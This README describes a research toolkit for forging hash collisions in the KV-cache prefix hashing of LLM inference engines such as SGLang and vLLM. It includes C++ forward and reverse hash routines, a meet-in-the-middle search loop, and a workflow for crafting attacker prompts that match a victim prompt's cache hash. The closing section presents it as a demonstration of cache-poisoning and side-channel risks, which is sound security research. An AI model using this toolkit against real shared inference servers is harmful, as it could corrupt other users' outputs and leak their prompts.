# KV Cache Hash Collision Attack Tools

This directory contains a toolkit for performing hash collision attacks on KV Cache prefix hashing in LLM inference engines (such as SGLang, vLLM).

## Directory Structure

```
kv_cache/
├── omp_collision_cd.cpp    # C++ collision search core program (OpenMP parallelized)
├── hash_coll.py            # Cross-prompt hash collision script (attacker vs victim)
├── selfhash.py             # Self-hash collision script (within the same prompt)
└── README.md               # This document
```

---

## 1. C Simulation of Python's Built-in Hash Algorithm

We precisely simulated Python's built-in `hash()` function in C++ for handling the following types:

- **None** type
- **Boolean values**: `True`, `False`
- **Numeric types**: integers (`int`)

### Core Algorithm

Python's `hash()` function uses an iterative accumulation approach when hashing tuples. We implemented both forward and reverse hash functions in C++:

**Forward hash function** (corresponding to Python's tuple hash accumulation step):

```cpp
ull abchash(ull acc, ull abc) {
    acc += abc * 14029467366897019727ULL;
    acc = ((acc << 31) | (acc >> 33));
    acc *= 11400714785074694791ULL;
    return acc;
}
```

**Reverse hash function** (used to reverse-engineer intermediate states from target hash):

```cpp
ull statereversehash(ull acc, ull i) {
    acc *= 614540362697595703ULL;  // Multiplicative inverse
    acc = (acc & 0x7FFFFFFFFFULL) << 33 | (acc >> 31);  // Reverse bit shift
    acc -= i * 14029467366897019727ULL;
    return acc;
}
```

**Last step reverse** (undo the final step of hashing):

```cpp
ull lastreverseHash(ull expected, ull len) {
    ull acc = expected;
    acc -= (len ^ 2870177450012600261ULL) ^ 3527539;
    return acc;
}
```

---

## 2. Bidirectional Birthday Attack (Meet-in-the-Middle Attack)

We employ the classic **Meet-in-the-Middle** attack strategy, also known as a **bidirectional birthday attack**, to significantly reduce the time complexity of collision search.

### Attack Principle

Suppose we need to find 4 values `(a, b, c, d)` such that:
```
forward_hash(initial_hash, a, b) == reverse_hash(target_hash, c, d)
```

Traditional brute-force search requires O(N⁴) time complexity, while bidirectional search reduces it to O(N²) time + O(N²) space:

### Three-Phase Search Process

**Phase 1: Forward Hash Pre-computation**
- Iterate through all possible `(a, b)` combinations
- Compute `forward_hash(initial_hash, a, b)`
- Store results in a hash table (HashSet)

```cpp
for (a = 1<<8; a < 1<<15; ++a) {
    ahash = abchash(initial_hash, a);
    for (b = 1<<8; b < 1<<16; ++b) {
        bhash = abchash(ahash, b);
        abset.insert(bhash);
    }
}
```

**Phase 2: Reverse Hash Lookup**
- Iterate through all possible `(c, d)` combinations
- Compute `reverse_hash(target_hash, c, d)` from the target hash
- Search for matches in the Phase 1 hash table

```cpp
for (d = 1<<8; d < 1<<17; ++d) {
    l1hash = statereversehash(lhash, d);
    for (c = 1<<8; c < 1<<17; ++c) {
        l2hash = statereversehash(l1hash, c);
        if (abset.count(l2hash)) {
            // Collision found!
        }
    }
}
```

**Phase 3: Backtrack to Find (a, b)**
- Use the intermediate hash value found in Phase 2
- Re-iterate to find the corresponding `(a, b)` values

---

## 3. Block Size Requirements for Collision

### Minimum Block Size Constraint

**Collision requires: Block Size > 4**

This is because our collision scheme needs to insert 4 controllable tokens within a block (to store collision values `a, b, c, d`), while also requiring sufficient context tokens to maintain semantic coherence.

### Typical Configurations

| Block Size | Context Tokens | Collision Tokens | Total |
|------------|----------------|------------------|-------|
| 16         | 12             | 4                | 16    |
| 32         | 28             | 4                | 32    |
| 64         | 60             | 4                | 64    |

In the code, we use `block_size = 16` by default, where:
- 12 tokens are used to maintain semantic context
- 4 tokens (represented by placeholder `||||`) are used to fill in collision values

---

## 4. Hardware Resource Requirements

### Memory Requirements

**Minimum requirement: 200GB RAM**

Phase 1 needs to store a large number of forward hash results:
- Search range: `a ∈ [2⁸, 2¹⁵)`, `b ∈ [2⁸, 2¹⁶)`
- Number of combinations: approximately `2⁷ × 2⁸ = 2¹⁵` a-values, each with `2⁸` b-values
- Total storage entries: approximately `2²³` entries
- 8 bytes per entry + hash table overhead ≈ requires approximately 200GB memory

### Time Requirements

**Estimated runtime: approximately 1 hour**

- Phase 1 (forward computation): approximately 30-40 minutes
- Phase 2 (reverse lookup): approximately 15-20 minutes
- Phase 3 (backtracking): < 5 minutes

Using OpenMP multi-threading parallelization can significantly accelerate the process. A multi-core CPU is recommended.

### Compilation Command

```bash
g++ -O3 -fopenmp -o omp_collision_cd omp_collision_cd.cpp
```

---

## 5. Detailed Workflow

### 5.1 C++ Core Program: `omp_collision_cd.cpp`

This is the core engine for collision search, using OpenMP for multi-threaded parallelization.

#### Input Parameters

```bash
./omp_collision_cd <initial_hash> <target_string_hash> <length>
```

| Parameter | Description |
|-----------|-------------|
| `initial_hash` | Cumulative hash of attacker's prompt before the target block (after lastreverseHash processing) |
| `target_string_hash` | Target cumulative hash of victim's prompt |
| `length` | Total number of tokens in the block (used for final hash calculation) |

#### Output

The program outputs the found collision values:
```
Found reverse result: <l2hash>  c: <c_value>  d: <d_value>
Found pair -> a: <a_value> b: <b_value>
```

#### OpenMP Optimization

- Uses Thread-Local Storage to eliminate lock contention
- Each thread maintains an independent hash set, merged at the end
- Uses `schedule(dynamic)` for dynamic load balancing

### 5.2 Cross-Prompt Collision Script: `hash_coll.py`

Used to create hash collisions between an **attacker's prompt** and a **victim's prompt** in KV Cache.

#### Input Files

- `attacker_template.txt`: Attacker's prompt template containing placeholder `||||`
- `victim.txt`: Victim's prompt

#### Workflow

1. **Read files**: Load attacker template and victim prompt

2. **Tokenize**: Convert text to token IDs using Qwen2.5 tokenizer

3. **Locate placeholder**: Find the position of `||||` in attacker's prompt, determine target block index

4. **Calculate target hash**:
   - Compute cumulative hash of victim's prompt from start to end of target block
   - This is the target value we want to collide with

5. **Calculate initial hash**:
   - Extract 12 context tokens from attacker's target block
   - Compute cumulative hash up to before the target block
   - Apply `lastreverseHash` reverse processing to get C++ program input

6. **Call C++ collision program**:
   ```python
   run_collision_cd(initial_hash_for_cpp_tool, cumulative_victim_hash_at_target, 18)
   ```

7. **Obtain collision values**: Program outputs `(a, b, c, d)` four values to replace the placeholder

#### Constraints

- Attacker and victim token lengths must be equal
- Placeholder `||||` cannot cross block boundaries

### 5.3 Self-Hash Collision Script: `selfhash.py`

Used to create hash collisions **within the same prompt**, making different block positions produce the same cumulative hash value.

#### Input Files

- `two_code/3.txt`: Prompt text containing placeholder `||||`

#### Workflow

1. **Read and Tokenize**:
   - Read input text
   - Split by `||||`, get the part before placeholder
   - Convert to token IDs

2. **Length Validation**:
   - Ensure token length ≡ 12 (mod 16)
   - This ensures collision tokens are exactly at the end of a block

3. **Calculate Reference Hash**:
   - Compute first block's hash as reference target
   - Compute cumulative hash of current (incomplete) token sequence

4. **Reverse Processing**:
   ```python
   initial_hash_for_collision = lastreverseHash(current_hash, 14)
   ```

5. **Call Collision Program**:
   ```python
   run_collision_cd(initial_hash_for_collision, first_block_hash, 18)
   ```

6. **Output Results**: The found `(a, b, c, d)` values can make the extended prompt produce a cumulative hash collision with the first block

---

## 6. Usage Examples

### Compile C++ Program

```bash
cd kv_cache
g++ -O3 -fopenmp -o omp_collision_cd omp_collision_cd.cpp
```

### Run Cross-Prompt Collision

```bash
# Prepare input files
echo "Your attacker prompt with |||| placeholder here" > attacker_template.txt
echo "Victim prompt to collide with" > victim.txt

# Run collision script
python3 hash_coll.py
```

### Run Self-Collision

```bash
# Prepare input files
mkdir -p two_code
echo "Your prompt ending with |||| placeholder" > two_code/3.txt

# Run collision script
python3 selfhash.py
```

---

## 7. Security Implications

This toolkit demonstrates potential security risks in the KV Cache prefix caching mechanism of LLM inference engines:

1. **Cache Poisoning Attack**: Attackers can craft specific prompts that share cache with victim's prompts
2. **Information Leakage**: Through timing side-channel analysis, attackers may infer victim's prompt content
3. **Quality of Service Attack**: Malicious collisions may cause incorrect cache hits, affecting model output quality

---

## 8. References

- `tuplehash` implementation in Python source code
- Cryptographic principles of birthday attacks and meet-in-the-middle attacks
- Prefix caching implementation in SGLang / vLLM
